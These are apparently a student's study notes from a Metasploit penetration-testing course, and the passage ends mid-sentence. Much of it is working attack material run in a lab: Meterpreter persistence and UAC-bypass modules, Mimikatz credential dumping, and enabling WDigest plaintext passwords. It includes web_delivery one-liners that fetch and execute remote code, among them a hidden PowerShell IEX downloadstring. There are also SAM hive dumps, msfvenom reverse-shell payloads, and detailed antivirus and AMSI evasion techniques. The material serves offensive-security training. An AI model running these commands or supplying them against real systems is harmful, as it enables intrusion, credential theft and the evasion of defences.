### 1.6.11 Windows local-exploit examples
- `meterpreter >  use exploit/windows/local/persistence` — Create autostart reg key on target to run payload
- `meterpreter >  use exploit/windows/local/bypassuac` — Launch a new payload session with UAC (admin) token
- `meterpreter >  use exploit/windows/local/s4u_persistence` — Use the “schedule for user” service to run a payload with the limited privileges of
  the given user account on the box
- `meterpreter >  use exploit/windows/local/current_user_psexec` — Upload a payload file to current victim, share that file, then create service on
  new RHOSTS targets, telling them to connect to  the UNC name (\\\\<Target1>\...) of the share and
  run payload.
- `meterpreter >  use exploit/windows/local/paylod_inject` — Simply injects a Metasploit payload of your choosing inside a process of your
  choosing and creates a thread of execution for the payload. Thus, you can inject arbitrary
  payloads into anything running on the box you have sufficient privileges to inject into.
- *Note: The most potent scripts to attack and the backbone of Metasploit!*  Google this:
  “more than just the good old run key”
### 1.6.12 Scripts, post modules, and local exploits compared
- 1) Meterpreter scrips Meterpreter > run <script> — Useful to run in-line inside of
  Meterpreter prompt within an interactive session
- 2) Post Modules meterpreter > background
msf6 > use post/<path>
msf6 > set session <N>
msf6 >
  run
- Useful to apply from msfconsole prompt across an already-existing session
- 3) Local exploits meterpreter > background
msf6 > use exploit/<OS>/local/<exploit>
msf6 > set
 PAYLOAD <payload> msf6 > set session <N>
msf6 > exploit
- Useful to run another payload to create a new session on an already exploited target
## 1.7 Credential harvesting
### Lab 1.2: Kiwi and WDigest credential testing
Microsoft has changed Windows behavior - by default, Windows 8.1 and Windows 10 (both 32- and 64-bit versions) will [no longer store the plaintext password](https://support.microsoft.com/en-us/help/2871997/microsoft-security-advisory-update-to-improve-credentials-protection-a).
If you have extra time, you can investigate changing the relevant registry entry. Run `regedit.exe` on the Windows virtual machine, browse to `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\WDigest`, then make a new DWORD named `UseLogonCredential` and set the value to 1.
Attackers with prolonged access to machines can also set this registry entry in order to retrieve the plaintext password. Alternatively, they can use the Pass-the-Hash technique for nearly all operations (except logging in interactively or in most cases via Remote Desktop).
meterpreter > load kiwi
Loading extension kiwi...
.#####.   mimikatz 2.2.0 20191125 (x86/windows)
.## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
## / \\ ##  /* Benjamin DELPY gentilkiwi ( benjamin@gentilkiwi.com )
## \\ / ##       > http://blog.gentilkiwi.com/mimikatz
'## v ##'        Vincent LE TOUX            ( vincent.letoux@gmail.com )
'#####'         > http://pingcastle.com / http://mysmartlogon.com  */
[!] Loaded x86 Kiwi on an x64 architecture.
```

Since Mimikatz will be accessing sensitive memory locations (most notably [lsass.exe](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)), it does need
native memory access, which means it needs to be loaded in a process with the native architecture.
If the victim machine is 64-bit, `meterpreter` needs to be hosted in a 64-bit process as well. The
`sysinfo` command shows us the information we'll need:

```console
meterpreter > sysinfo
Computer               : SEC580-WINDOWS
OS                            : Windows 10 (10.0 Build 19044).
Architecture           : x64
System Language : en_US
Domain                    : WORKGROUP
Logged On Users   : 2
Meterpreter             : x64/windows
```

### Investigating `UseLogonCredential` and its effect on `kiwi`

As mentioned earlier, examine the behavior of the `UseLogonCredential` value under the `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\WDigest` key. *Does
it require a reboot to take effect, or does locking the machine and re-entering the **sec580**
password suffice for inserting the plaintext credential into memory?*

#### Before locking the workstation

```console
meterpreter > creds_all
[+] Running as SYSTEM
[*] Retrieving all credentials
msv credentials
===============
Username  Domain          NTLM                              SHA1
--------  ------          ----                              ----
sec580    SEC580-WINDOWS  3c7cee7d12aebbdab75910e0b6d2ac4f  1868d247b85689f47a1fd55ee836ae781ae7aac5
wdigest credentials
===================
Username         		Domain          			Password
--------       		 	 ------         	 		--------
(null)           			(null)        	 		 (null)
SEC580-WINDOWS$  	WORKGROUP      		 (null)
sec580          			 SEC580-WINDOWS 		 (null)
kerberos credentials
====================
Username         	Domain          		Password
--------        		 ------          		--------
(null)           		(null)          		(null)
sec580           		SEC580-WINDOWS  (null)
sec580-windows$  	WORKGROUP       (null)
```

#### After unlocking the workstation

```console
meterpreter > creds_all
[+] Running as SYSTEM
[*] Retrieving all credentials
msv credentials
===============
Username  Domain        			 NTLM                              SHA1
-------- 						------         			 ----                              ----
sec580    					SEC580-WINDOWS  3c7cee7d12aebbdab75910e0b6d2ac4f  1868d247b85689f47a1fd55ee836ae781ae7aac5
wdigest credentials
===================
Username         		Domain        	                        Password
--------         			------         			 --------
(null)      			(null)         			(null)
SEC580-WINDOWS$ 	WORKGROUP       		(null)
sec580           			SEC580-WINDOWS  		sec580
kerberos credentials
====================
Username         Domain          		Password
--------        	    ------         		 	--------
(null)           	   (null)          			(null)
sec580              SEC580-WINDOWS  	(null)
sec580-windows$  WORKGROUP       	(null)
```

You can set this registry key inside an administrative command prompt on Windows with the following command:

```console
meterpreter >  reg setval -k 'HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest' -t REG_DWORD -v UseLogonCredential -d 1
```

Successfully set UseLogonCredential of REG_DWORD.

<<<< Stuff not supper relevant>>>>

## 1.8 Reconnaissance

### 1.8.2 Metasploit reconnaissance

- Things to hunt for: 1.- Username format 2.- Email format 3.- Breached credentials (could be AD
  credentials) 4.- 1FA services

```console
msf6 > use auxiliary/gather/search_email_collector
msf6  auxiliary(gather/search_email_collector) > set domain cscui.edu
msf6  auxiliary(gather/search_email_collector) > set outfile /tmp/results.txt
```

### 1.8.4 DNS enumeration

- `msf6 auxiliary(gather/enum_dns) >` — Additional options are built into this module.
- **Found by Options** — ENUM_AXFR: This feature attempts a zone transfer from the target DNS
  server, trying to pull the zone file which is loaded with all kinds of DNS records for the target
  environment.
- **Found by Options** — ENUM_SRV: This option makes enum_dns search the target environment for
  DNS SRV records of the most common service types offered on the Internet, such as kerberos, ldap,
  sip, ftp, http, nntp, smtp, and many more.
- **Found by Options** — ENUM_SRV: This option makes enum_dns search the target environment for
  DNS SRV records of the most common service types offered on the Internet, such as kerberos, ldap,
  sip, ftp, http, nntp, smtp, and many more.
- Mail servers must have forward & reverse pointers

## Lab 1.3: Client-side attacks

### Step 2: Creating a `windows/x64/meterpreter_reverse_https` stageless payload

- `msf6 > use payload/windows/x64/meterpreter_reverse_https` — Warning!!! Make sure you selected `windows/x64/meterpreter_reverse_https` is *stageless* payload and about 200
  kilobytes as an executable. `windows/x64/meterpreter/reverse_https` is staged/stager and is around a 7 kilobyte file. A stager
  will not successfully phone home to an `exploit/multi/handler` set to receive a stageless payload, and vice
  versa. Stages provide functionality when running on the target system. Stagers load a stage into a
  target's memory and provide communications with it; stages provide functionality when running on
  the target system.
- `msf6 payload(windows/x64/meterpreter_reverse_https) > set LHOST 192.168.1.241` — Payload: setup locaLHOST
- `msf6 payload(windows/x64/meterpreter_reverse_https) > generate -h` — Generates a payload. Datastore options may be supplied after normal options.

```console
msf6 payload(windows/x64/meterpreter_reverse_https) > generate -f exe -o /share/meterpreter_reverse_https.exe
[*] Writing 209408 bytes to /tmp/meterpreter_reverse_https.exe...
```

- `msf6 payload(windows/x64/meterpreter_reverse_https) > use exploit/multi/handler [*] Using configured payload generic/shell_reverse_tcp` — **Set up the handler!**

```console
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter_reverse_https
```

```console
msf6 exploit(multi/handler) > set LHOST 192.168.1.241
```

```console
msf6 exploit(multi/handler) > set ExitOnSession false
```

```console
msf6 exploit(multi/handler) > exploit -j -z
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.
[*] Started HTTPS reverse handler on https://192.168.1.241:8443
```

```console
msf6 exploit(multi/handler) >
[*] https://10.10.10.10:8443 handling request from 10.10.10.20; (UUID: v7gss3pv) Redirecting stageless connection from /TdebKZtMP00huiC4R7GqxATKgutjz4cXwPuk1ks8NhLp2dpV8AGJ0X6fvqoTjGf9p_rzRGOpLKm5S2ELX916rXQxuSOuGVa_WC with UA 'Mozilla/5.0 (Macintosh; Intel Mac OS X 12_2_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.81 Safari/537.36'
[*] https://10.10.10.10:8443 handling request from 10.10.10.20; (UUID: v7gss3pv) Attaching orphaned/stageless session...
[*] Meterpreter session 1 opened (10.10.10.10:8443 -> 127.0.0.1 ) at 2024-04-02 04:37:19 +0000
```

### Step 3: Creating a Python web_delivery command

```console
msf6 exploit(multi/handler) > use exploit/multi/script/web_delivery
[*] Using configured payload python/meterpreter/reverse_tcp
msf6 exploit(multi/script/web_delivery) > show targets   Exploit targets:    Id  Name    --  ----    0   Python    1   PHP    2   PSH    3   Regsvr32    4   pubprn    5   SyncAppvPublishingServer    6   PSH (Binary)    7   Linux    8   Mac OS X
msf6 exploit(multi/script/web_delivery) > set target 0 target => 0
msf6 exploit(multi/script/web_delivery) > set LHOST 10.10.10.10 LHOST => 10.10.10.10
msf6 exploit(multi/script/web_delivery) > exploit -j -z
[*] Exploit running as background job 1.
[*] Exploit completed, but no session was created.
[*] Started reverse TCP handler on 10.10.10.10:4444
msf6 exploit(multi/script/web_delivery) >
[*] Using URL: http://10.10.10.10:8080/t6jxyNwMo2uAhsA
[*] Server started.
[*] Run the following command on the target machine: python -c "import sys;import ssl;u=__import__('urllib'+{2:'',3:'.request'}[sys.version_info[0]],fromlist=('urlopen',));r=u.urlopen('http://10.10.10.10:8080/t6jxyNwMo2uAhsA', context=ssl._create_unverified_context());exec(r.read());"
```

### Step 4: Creating a PowerShell web_delivery command

```console
msf6 exploit(multi/script/web_delivery) > show targets  Exploit targets:    Id  Name    --  ----    0   Python    1   PHP    2   PSH    3   Regsvr32    4   PSH (Binary)
msf6 exploit(multi/script/web_delivery) > set target 2 target => 2
msf6 exploit(multi/script/web_delivery) > set payload windows/x64/meterpreter/reverse_https payload => windows/x64/meterpreter/reverse_https
msf6 exploit(multi/script/web_delivery) > exploit -j -z
[*] Exploit running as background job 1.
[*] Exploit completed, but no session was created.
msf6 exploit(multi/script/web_delivery) >
[*] Started HTTPS reverse handler on https://10.10.10.10:8443
[*] Using URL: http://0.0.0.0:8080/jMLQVt
[*] Local IP: http://10.10.10.10:8080/jMLQVt
[*] Server started.
[*] Run the following command on the target machine: powershell.exe -nop -w hidden -c $u=new-object net.webclient;$u.proxy=[Net.WebRequest]::GetSystemWebProxy();$u.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;IEX $u.downloadstring('http://10.10.10.10:8080/jMLQVt');
```

## 1.9 Scanning and databases

### 1.9.2 Port scanning and databases

- `msf6 > use auxiliary/scanner/portscan/<module>` — To invoke port scanning functionality, the penetration tester selects the
  appropriate auxiliary module by running:
- `use auxiliary/scanner/portscan/ack` — This scan generates ACK packets in an attempt to determine which ports are allowed
  through a firewall.
- `use auxiliary/scanner/portscan/ftpbounce` — This method bounces a TCP scan off of an FTP server that supports the PORT command
  to make a connection to an arbitrary IP address, making it look like the FTP server launched the
  port can.
- `use auxiliary/scanner/portscan/syn` — This is a SYN (half-open) scan (SYN, SYN-ACK) followed by RESET. It tends to be
  faster and is slightly stealthier (if the end system is logging connections, no true connection
  actually occurs with this scan, and thus, won't be logged.) Note: nmap equivalent: Flags -sS
- `use auxiliary/scanner/portscan/tcp` — This scan attempts to complete the three-way handshake with each target port (SYN,
  SYN-ACK, ACK). When it finds an open port, it tears down the connection gracefully using a FIN
  packet. Note: nmap equivalent: Flags -sT
- `use auxiliary/scanner/portscan/xmas` — This option generates packets with the FIN/PSH/URG control bits set for a so-called
  **"Christmas Tree"** scan. Some systems respond in different ways to such packets if ports are
  opened or closed.

### 1.9.3 UDP port scanning

- `msf6 > use auxiliary/scanner/discovery/udp_sweep` — Once RHOSTS targets are set, Metasploit sends one UDP packet to each port.
- DNS (UDP port 53),  NetBIOS (UDP port 137),  Portmapper (UDP port 111),  Microsoft SQL Server
  (UDP port 1434),  NTP (UDP port 123),  SNMP (UDP port 161),  Sentinel Server (UDP port 5093), and
  others.
  - The module parses it for useful information about that target associated with the given
    protocol.

### 1.9.4 Service scanning

```console
msf6 > use auxiliary/scanner/smb/smb_version
msf6 auxiliary(scanner/smb/smb_version) > set rhosts 10.10.10.20 rhosts => 10.10.10.20
msf6 auxiliary(scanner/smb/smb_version) > run
[*] 10.10.10.20:445 - SMB Detected (versions:1, 2, 3) (preferred dialect:SMB 3.1.1) (compression capabilities:LZNT1) (encryption capabilities:AES-128-CCM) (signatures:optional) (guid:{104c5a38-e38c-404c-ab35-e04f81541340}) (authentication domain:SEC580-WINDOWS)
[+] 10.10.10.20:445 - Host is running Windows 10 Enterprise (build:19044) (name:SEC580-WINDOWS) (workgroup:WORKGROUP)
[*] 10.10.10.20: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

### 1.9.5 Metasploit database commands

- `db_status` — Show the status of the current database.
- `db_connect [path/name]` — Connect to the database.
- `db_disconnect` — Disconnect from the database.
- `db_export` — Write database contents to a file ... xml (for hosts, ports, vulns) or pwdump (for
  credentials)
  - Two formats are supported (invoked with "-f xml <filename>" or "-f pwdump <filename>"). The
    xml format contains information about hosts, ports, vulnerabilities, and other information in
    the database. The pwdump format exports only credentials obtained from target hosts, including
    SMB hashes (LANMAN and NT hashes), SSH private keys, and plaintext credentials, which may be
    sniffed or cracked using the sniffing and password cracking features of Metasploit, which
    we'll     discuss in more detail in 580.2.

### 1.9.6 Metasploit database contents

![[metasploit-11.png]]

- Metasploit includes other tables associated with notes (so a penetration tester can associate
  working notes with a given host), loot (pilfered information grabbed by post modules, such as
  credentials), and clients (so we can exploit client-side software such as browsers based on
  information gathered in the database).

### 1.9.7 Importing scan data

```console
msf6 > db_nmap -p 445 10.10.10.20 -sV
[*] Nmap: Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-08 02:22 UTC
[*] Nmap: Nmap scan report for 10.10.10.20
[*] Nmap: Host is up (0.00061s latency).
[*] Nmap: PORT STATE SERVICE VERSION
[*] Nmap: 445/tcp open microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)
[*] Nmap: MAC Address: 00:0C:29:56:FC:6F (VMware)
[*] Nmap: Service Info: Host: SEC580-WINDOWS; OS: Windows; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 23.03 seconds
```

- Similarly, you can import the results from a variety of other port, service, and vulnerability
  scanners using the “db_import” command. In particular, Metasploit can automatically recognize the
  format of, and import NeXpose Simple XML, Export XML files, Amap files (created with the -o -m
  option), QualysGuard XML files, Nessus NBE, XMLv1, and XMLv2.
- `msf6 > db_nmap -iL /tmp/raw_hosts -sV -A -p 22,3389` — To scan the list of hosts from your file, you'll use the `-iL` option (input
  list) followed by the path to your file.

***Notes: ps aux | grep [n]map Won’t show nmap on grep***

### 1.9.8 Viewing database contents

- To view the contents of various aspects of the database, we have several commands: hosts: list
  hosts (-c <col1,col2>, --up, -o <file>) services: list services (-a, -c, -u, -s <serv1...>, -p
  <port1...>, -o <file>) notes: list notes (-a, -t <type1,type2>) vulns: list all vulnerabilities
  (-p <port1...>, -s <serv1,...>) loot: list loot gathered by post modules (-t <type1,type2>)
- **DELETE FROM hosts;** — ***Will drop all hosts from the database, like drop DB.***

```console
msf6 > loot  Loot ==== host         service  type            name                       content     info            path ----         -------  ----            ----                       -------     ----            ---- 10.10.10.20           windows.hashes  SEC580-WINDOWS_hashes.txt  text/plain  Windows Hashes  /root/.msf4/loot/20220418215401_default_10.10.10.20_windows.hashes_966017.txt 10.10.10.20           windows.hashes  SEC580-WINDOWS_hashes.txt  text/plain  Windows Hashes  /root/.msf4/loot/20220418215409_default_10.10.10.20_windows.hashes_512610.txt
```

## 1.10 Antivirus and payloads

### 1.10.2 Antivirus, antimalware, and EDR tools

- **Static detections:** Search each EXE/DLL on load for bad strings and patterns.
- **Runtime API hooks:** Inspect API calls and search for bad strings and patterns.
- **AMSI:** Scan PowerShell, JavaScript, and other supported scripting content.
- **Userland hooks**
- **Kernel-level hooks:** Modern Windows avoids kernel patching because of PatchGuard; mini-filter
  drivers are used instead. This approach can produce false positives and has fewer signatures.
- **Dynamic detection:** Use brief behavioral emulation; this can also produce false positives and has fewer signatures.

### 1.10.4 AMSI (anti-malware scan interface)

- **[amsi.fail](https://amsi.fail/) introduced in 2015** — If they don’t support amsi don’t buy it.

```console
C:\\Users\\student>powershell
```

```console
PS C:\\Users\\student> $PSVersionTable  Name                           Value ----                           ----- PSVersion                      5.1.19041.1645 PSEdition                      Desktop PSCompatibleVersions           {1.0, 2.0, 3.0, 4.0...} BuildVersion                   10.0.19041.1645 CLRVersion                     4.0.30319.42000 WSManStackVersion              3.0 PSRemotingProtocolVersion      2.3 SerializationVersion           1.1.0.1
```

```console
PS C:\\Users\\student> powershell -version 2 Version v2.0.50727 of the .NET Framework is not installed and it is required to run version 2 of Windows PowerShell.
```

### 1.10.5 Fundamental antivirus limitations

- Loading additional DLLs, writing to other processes' memory, creating new threads, extracting
  compress content, checking for debuggers, and more.
- Financial trade-offs:
  - Accepting false negatives
  - Brittle signatures

### 1.10.6 Challenges for security professionals

- Don’t talk about their bypass methods
- Antiviruses target the use of public toolsets

- Metasploit
- Empire
- Covenant
- Veil-Evasion
- Never upload to VirusTotal

### 1.10.7 Antivirus bypass methods (I)

- 1) Use non-malicious software in malicious ways (preferred)
- Instead of Mimikatz.exe use dump LSASS memory with Task Manager and extract passwords elsewhere
  (or hibernate and grab hiberfil.sys)
  - Put the device under hibernate, boot to iso extract hiberfil.sys all passwords are there.
- Instead of hashdump, save out registry hives and extract hashes elsewhere.
- Instead of meterpreter (at first), use Remote Desktop, mRemote-NG, TeamViewer, Splashtop, Quick
  Assist, etc.
![[metasploit-12.png]]

```text
reg save HKLM\\SAM C:\\Windows\\Temp\\SAM.hive
reg save HKLM\\SYSTEM C:\\Windows\\Temp\\System.hive
```

- Run both commands from an administrative shell to save the SAM and SYSTEM hives.
- **Impacket secretsdump.py** — A tool for dumping LM hashes.
- Command: `secretsdump.py`

### 1.10.8 Example: using legitimate software

If the company uses legitimate software, the attackers will use that same software and sell access
to hackers. There is no need to disguise if the company itself uses the same software.

### 1.10.9 Antivirus bypass methods (II)

- **2) Make it an unfair fight** — In general, avoid fair fights (both against AV and in life)

```text
Run inside PowerShell version 2, which doesn’t support AMSI, even on Windows 10 or 11
```

- **Use API calls that aren’t intercepted (recon using pe-sieve)** — [https://github.com/hasherezade/pe-sieve](https://github.com/hasherezade/pe-sieve)
![[metasploit-13.png]]
- “Unhook” API calls so antivirus doesn’t have any visibility
- **Detect AV’s sandboxed environments and run different there** — [https://github.com/search?q=sandbox+evation&ref=opensearch&type=repositories](https://github.com/search?q=sandbox+evation&ref=opensearch&type=repositories) Use open source
  tools to detect sandboxes!
- **Encrypt the payload and only decrypt at runtime (Hyperion)** — [https://github.com/nullsecuritynet/tools/tree/main/binary/hyperion](https://github.com/nullsecuritynet/tools/tree/main/binary/hyperion)
- **Add extra strings (from legitimate software) to increase the “goodness” score** — Running
  strings.exe (from Sysinternals) from an active Steam library and incorporating many of those
  unique strings into a binary may result in a lowered detection ratio.
- **Add extra data to go above certain thresholds** — Similarly, adding additional data,
  especially beyond certain thresholds (50 megabytes in particular), often results in AV ignoring
  binaries entirely.
- Copy paste all of Mimikatz and use it under PowerShell Version 2 (AMSI doesn’t support version
  2) **LOL ;)**  [https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-Mimikatz.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-Mimikatz.ps1)

### 1.10.10 Antivirus bypass methods (III)

- 3) If necessary: Stack the odds in your favor before a fair fight through the following methodology:
- Install the AV in an isolated virtual machine (which doesn’t report to vendor or client)
- Update AV signatures
- Disconnect network adapter
- Create a snapshot
- Introduce malware
- If discovered, modify and repeat as necessary
- Revert to snapshot (no matter what)

### 1.10.11 Application control

- AV (stopping malicious software while allowing legitimate software) has a literally impossible
  job
- There are infinite ways to accomplish a given task, whether it’s “Hello World”, meterpreter,
  Mimikatz, or ransomware
- Determining whether software is “malicious” is definitely a harder problem than the Halting
  Problem, which was proven impossible to solve in 1936
  - [https://en.wikipedia.org/wiki/Halting_problem](https://en.wikipedia.org/wiki/Halting_problem)
- Instead, focus on application control, only allowing known-good software, such as
  Microsoft-signed binaries, known vendor software, and internally-developed applications

### 1.10.12 Application control bypasses

- Allowing only signed Microsoft binaries isn’t 100% effective
- Some signed binaries allow arbitrary code execution directly • Some refer to these as
  “LOLBINS” for Living Off the Land BINaries • Example: MSBuild.exe allows compiling applications
  and running arbitrary C# code • Many are documented at [https://lolbas-project.github.io/](https://lolbas-project.github.io/) (Living Off the Land Binaries
  And Scripts)
![[metasploit-14.png]]
- Verified AppLocker bypasses for Default rules This list contains all the bypasses that has been
  verified to bypass AppLocker default rules.
  - [https://github.com/api0cradle/UltimateAppLockerByPassList/blob/master/VerifiedAppLockerBypasses.md](https://github.com/api0cradle/UltimateAppLockerByPassList/blob/master/VerifiedAppLockerBypasses.md)

### 1.10.13 Antivirus attack surface

- Some attributes of AV:
- Highly Privileged • Often not sandboxed • Evaluates untrusted inputs and code • Often not
  logged • Sometimes has poor software protections
  - [**https://googleprojectzero.blogspot.com/2016/06/how-to-compromise-enterprise-endpoint.html**](https://googleprojectzero.blogspot.com/2016/06/how-to-compromise-enterprise-endpoint.html)

### 1.10.14 A stronger approach to antivirus

- Rely on detection in-depth and rapid response, not solely preventive controls Plug AV alerts
  into monitoring feeds for Security Operations Centers React quickly to AV alerts, including root
  cause analysis Don’t pick products based on the Gartner Magic Quadrant, but factor it into your
  own evaluations Spend effort on application control, with EDR and AV as additional layers
![[metasploit-15.png]]

### 1.10.15 msfvenom

Many of the payloads in Metasploit can be exported in a variety of different formats • For example,
we can create .exe files with a payload that executes when a user runs it • But it can go much
further than that! .vba for Microsoft Office macros (PowerPoint, Excel, Word) .c for C code .war for
creating malicious Java apps that launch when a user navigates to your malicious site Raw shellcode,
to be embedded or transformed by other utilities

### 1.10.16 Example: msfvenom usage

- Many output formats are available: msfvenom ‐‐list formats For better AV resistance, choose a
  source format (like C, C#, Python), insert that source into an existing tool, then recompile/build
  "msfvenom -l" and msfvenom will show usage and all the available payloads.
![[metasploit-16.png]]
- `msf > info payload/windows/meterpreter/reverse_tcp` — If you are curious as to what the options are for a particular payload, simply
  start msfconsole, then run "info" for that particular payload. The above command would return some
  basic information about the payload (i.e., authors, whether it is a stage or a stager, size, etc.)
  and the required options for that specific payload. Next, we need to specify the output type for
  the executable. We then save the resulting file with the -o option to save the payload with our
  chosen name.

### 1.10.17 msfvenom output formats

- C, Perl, Raw, VBS, VBA Good for inserting your payload into existing executables  ELF Executable
  and Linkable format. This is used for creating Linux executables.  EXE For creating Windows
  executables  Raw It depends on the payload style (PHP for php/meterpreter, assembly for
  windows/meterpreter, etc.). Ruby Great for creating new payloads to use within Metasploit
  PowerShell Available by default on Windows 7 and above!
  - You can encode your payload and save them with a different name, then use them in your
    tests. Many times, this will bypass many IDS/IPS vendors.

### 1.10.18 Why msfvenom output may still be detected

- You would think that an executable created by msfvenom would be caught... right? • notevil.exe was
  detected by 53 out of 67 AV vendors • As penetration testers, we need to do better • We could use
  packing techniques (e.g., UPX) • Dodging AV is like hitting a moving target Threat groups commonly
  check their stagers against AV/EDR daily or more
- You need to always be trying new techniques, testing, and carefully re-testing your payloads
  before using them in a test. **In short, don’t get stuck on just one approach.**

### 1.10.19 Payload encoding

- Encoders were designed to allow payloads to fit the challenging restrictions of specific
  exploits.
- Encoding is designed to allow a payload to avoid specific “bad”  • characters Example: C that
  strings might are terminated prevent an by exploit a null byte working  (0x00), so payloads
  against C string buffer overflows can’t include that raw character without breaking • They also
  provide the ability to transform any payload, which helps avoid detection by antivirus engines •
  Not a design goal, but many AV signatures are still based on string  searches
- One of my favorite options is "msfvenom –l encoders," which will list the available encoders,
  along with their description and overall rating.
  - ****
![[metasploit-17.png]]
- If no encoder is specified, the ***default encoder*** "shikata_ga_nai" will be used. Shikata ga
  nai means "there is nothing that can be done about it”
- When running msfvenom, payloads can sometimes get corrupted by certain characters, causing the
  payload or the system to crash. To address this issue, you can use the -b option to specify which
  characters to avoid. However, identifying the problematic characters can be challenging for many
  penetration testers. Metasploit provides a tool called find_badchars.rb in the tools directory to
  assist with this. This tool requires a crash dump from gdb, windbg, or similar tools to analyze
  and identify bad characters. *While it is prudent to test and analyze payloads before deploying
  them to a target, this step is often overlooked.*   We can also **specify how many rounds of
  obfuscation** we want to use on our executable. For example, you can choose to perform 4 rounds of
  encoding by using the "-i 4" option.
- SGN is a **polymorphic binary encoder** for offensive security purposes such as generating
  statically undetecable binary payloads. It uses an additive feedback loop to encode given binary
  instructions similar to [LSFR](https://en.wikipedia.org/wiki/Linear-feedback_shift_register). This project is the reimplementation of the [original Shikata ga nai](https://github.com/rapid7/metasploit-framework/blob/master/modules/encoders/x86/shikata_ga_nai.rb) in
  golang with many improvements. [https://github.com/EgeBalci/sgn](https://github.com/EgeBalci/sgn)
![[metasploit-18.png]]

### 1.10.20 Sample msfvenom encoders

- php/base64 This encoder returns an encapsulated base64 string x64/xor Uses an 8-byte key and
  takes advantage of x64 relative addressing cmd/generic_sh Uses some standard Bourne shell variable
  substitution tricks + some cool Hex/Perl encoding x86/shikata_ga_nai (ALWAYS USE THIS ONE FOR x86)
  Polymorphic XOR additive feedback encoder x64/zutto_dekiru (ALWAYS USE THIS ONE x64) 64-bit
  equivalent of shikata_ga_nai
  - For example, /php/base64 will create an encapsulated base64 string within
    eval(base64_decode()). This is an excellent tactic if you want to insert your payload into a
    PHP     page. For 64-bit operating systems, msfvenom  supports the creation of an XOR payload
    with an     8-byte key and using the 64-bit instruction pointer as a base register. This
    allows the use of     position-independent code that will run in memory regardless of where in
    memory o it is placed.     Think of this as making your payload a shared library.
- Another approach to avoiding problematic characters in payloads is to use multiple different
  encoders chained together. The SET (Social-Engineer Toolkit) framework *supports this chaining
  method,* which some penetration testers consider to be the best approach.

### 1.10.21 msfvenom encoding example

- Encoding Example with msfvenom 1. Command Overview:     msfvenom -p windows/shell/reverse_tcp -e
  x86/shikata_ga_nai -i 5 -f exe LHOST=172.16.30.1 LPORT=4444 > plainrev_4444.exe
  - 2. Command Breakdown:    - Payload Specification:   - -p windows/shell/reverse_tcp     -
    Specifies the payload to use: windows/shell/reverse_tcp.        - Encoder Specification:     -
    -e x86/shikata_ga_nai         - Specifies the encoder to use: x86/shikata_ga_nai.    -
    Encoding Iterations:   - -i 5          - Specifies the number of encoding iterations: 5.    -
    Format Specification:    - -f exe        - Specifies the output format: executable file.    -
    Payload Parameters:        - LHOST=172.16.30.1 LPORT=4444          - Specifies the local host
    and port for the reverse shell.    - Output File:    - > plainrev_4444.exe   - Redirects the
    output to a file: plainrev_4444.exe. 3. Considerations:    - Antivirus Evasion:         - The
    main concern is whether the encoding will evade antivirus detection.      - Encoding can be
    done     perfectly, but if the target AV catches it, it is ineffective in a penetration test.
    4. Next     Steps:    - Analyze the effectiveness of the encoded executable.
![[metasploit-19.png]]
- `msfvenom -p php/reverse_php -e php/base64 -i 5 LHOST=10.10.10.10 LPORT=4444 -o encoded_rev_shell.php` — **Explanation: -p php/reverse_php**: Specifies the payload to be a PHP reverse
  shell. **-e php/base64**: Uses the `base64` encoder to encode the payload. PHP payloads
  typically use base64 encoding. **-i 5**: Specifies 5 iterations of encoding.
  **LHOST=10.10.10.10**: Sets the local host (your Kali machine's IP address). **LPORT=4444**: Sets
  the local port to listen on. **-o encoded_rev_shell.php**: Outputs the encoded payload to a file
  named `encoded_rev_shell.php`.

### 1.10.22 Evaluating antivirus detection

- VirusTotal Analysis: - The encoded malware was tested using VirusTotal, where 70% of antivirus
  (AV) engines detected it as malware.   Penetration Testing Insights: - Acceptance:   - One way to
  view this result is positively, as it indicates that AV vendors are improving their detection
  capabilities. - Bypassing AV:   - Penetration testers need to emulate cybercriminals and bypass AV
  detection.  Bypassing Techniques: - Identifying Conditions:   - Understand and avoid the
  conditions AV engines use for detection. - Brute Force Approach:   - Use a large number of
  encoders and obfuscation routines to create varied executables with different traits.   - If
  unsuccessful, try layering more encoders or increasing the number of encoding rounds.   - Note:
  This can be time-consuming, and excessive encoding is detectable by   AV vendors. - Preferred
  Option:   - Understand how `msfvenom` works and what AV vendors look for.   - Adjust payloads
  intelligently based on this understanding.   - Experiment with different encoders, templates, and
  techniques.   - Persistence and practice are essential for finding effective bypass methods.
![[metasploit-20.png]]

### 1.10.23 What antivirus engines detect

Encoding and AV Detection:  1. msfvenom's Encoding Process:    - `msfvenom` is effective at encoding
payloads.    - It creates executables using a template file: `template_x86_windows.exe`.  2. AV Detection:    - AV
vendors may be identifying executables based on this consistent template.    - AV technologies are
increasingly using behavioral (rather than content) based mechanisms for detection.  3. Modifying
Templates:    - To avoid detection, consider modifying the template file used by `msfvenom`.  4.
Detection Categories:    - Signature-based: Looks for specific strings at specific locations.    -
Heuristic-based: Flexible in searching for signatures, potentially detecting relocated malicious
code.    - Behavior-based: Examines the actions of a program (e.g., opening a shell, DLL injection,
firewall shutdown) to determine maliciousness.  5. Bypassing Detection:    *- Understanding and
bypassing all three detection categories is crucial for penetration testing.*

### 1.10.24 Template detection example

- AV Check on `template_x86_windows.exe`: 1. Template Detection:    - The `template_x86_windows.exe` file used by `msfvenom` has a
  23% detection rate on VirusTotal, even when it contains no payload.    - 16 out of 69 AV engines
  detected it as malicious.  2. Template Sources:    - Metasploit uses various template sources
  (DLLs, C code, executable tools like Apache Bench) based on output format and payload type.  3.
  Common Default Container:    - `template.exe` is the most commonly used default container by
